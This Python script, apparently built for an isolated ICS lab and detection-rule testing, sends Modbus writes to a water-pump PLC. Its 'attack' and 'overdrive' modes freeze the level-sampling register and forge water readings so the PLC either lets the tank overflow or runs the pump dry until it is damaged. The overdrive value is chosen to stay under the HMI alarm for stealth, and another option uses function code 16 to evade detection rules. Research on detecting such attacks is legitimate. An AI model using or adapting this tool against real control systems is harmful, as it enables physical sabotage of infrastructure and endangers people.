#!/usr/bin/env python3
# SPDX-License-Identifier: MIT
"""
【使用範圍聲明 / Authorized Use Only】
本腳本僅供授權隔離實驗環境（OT/ICS 虛擬網段）、安全研究與偵測規則驗證使用。
嚴禁在未經明確書面授權之真實工控系統或第三方網路執行任何讀取、寫入或測試指令。

攻擊與維護操作腳本（pymodbus==3.6.9），直接對現場設備下指令。

recon     只讀：回報水位、取樣間隔、抽水機
freeze    寫取樣間隔＝65535 秒，讓回報水位不再更新（凍結）
fake      寫回報水位＝指定值（預設 90 cm，低於停機門檻，PLC 會停抽水機）
attack    攻擊一：freeze＋fake(90)，偽造低水位 → PLC 停抽水機 → 實際水位上升 → 溢流
overdrive 攻擊二：freeze＋fake(160)，偽造高水位 → PLC 持續開抽水機 → 水抽乾 → 乾抽過熱毀損
          （160 ≥ PLC 開機門檻 150，又 < HMI 高水位警報 180，故 HMI 仍顯示「正常」，較隱蔽）
maint     合法維護：把取樣間隔改成指定值（預設 5 秒），用來測誤報
restore   把取樣間隔改回 2 秒（環境復原）

--fc16  改用功能碼 16（寫多個寄存器）送出，用來測偵測規則漏報
--value 覆寫 fake／overdrive 要寫入的回報水位
用法：python3 modbus_ops.py --field 172.30.0.10 attack
     python3 modbus_ops.py --field 172.30.0.10 overdrive
"""
import argparse
from datetime import datetime

from pymodbus.client import ModbusTcpClient


def write(c, addr, val, fc16):
    r = c.write_registers(addr, [val], slave=1) if fc16 else c.write_register(addr, val, slave=1)
    fc = 16 if fc16 else 6
    ok = "成功" if not r.isError() else f"失敗 {r}"
    print(f"[{datetime.now():%H:%M:%S}] 功能碼 {fc} 寫入 保持寄存器 {addr} = {val}：{ok}", flush=True)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--field", default="172.30.0.10")
    ap.add_argument("--port", type=int, default=502)
    ap.add_argument("--fc16", action="store_true")
    ap.add_argument("--value", type=int, default=None)
    ap.add_argument("cmd", choices=["recon", "freeze", "fake", "attack", "overdrive", "maint", "restore"])
    a = ap.parse_args()
    c = ModbusTcpClient(a.field, port=a.port)
    if not c.connect():
        raise SystemExit(f"無法連線 {a.field}:{a.port}")
    if a.cmd == "recon":
        hr = c.read_holding_registers(0, 2, slave=1).registers
        co = c.read_coils(0, 1, slave=1).bits[0]
        print(f"偵察：回報水位 {hr[0]} cm、取樣間隔 {hr[1]} 秒、抽水機 {'運轉' if co else '停止'}")
    if a.cmd in ("freeze", "attack", "overdrive"):
        write(c, 1, 65535, a.fc16)
    if a.cmd in ("fake", "attack"):
        write(c, 0, a.value if a.value is not None else 90, a.fc16)
    if a.cmd == "overdrive":
        write(c, 0, a.value if a.value is not None else 160, a.fc16)
    if a.cmd == "maint":
        write(c, 1, a.value if a.value is not None else 5, a.fc16)
    if a.cmd == "restore":
        write(c, 1, 2, a.fc16)
    c.close()


if __name__ == "__main__":
    main()
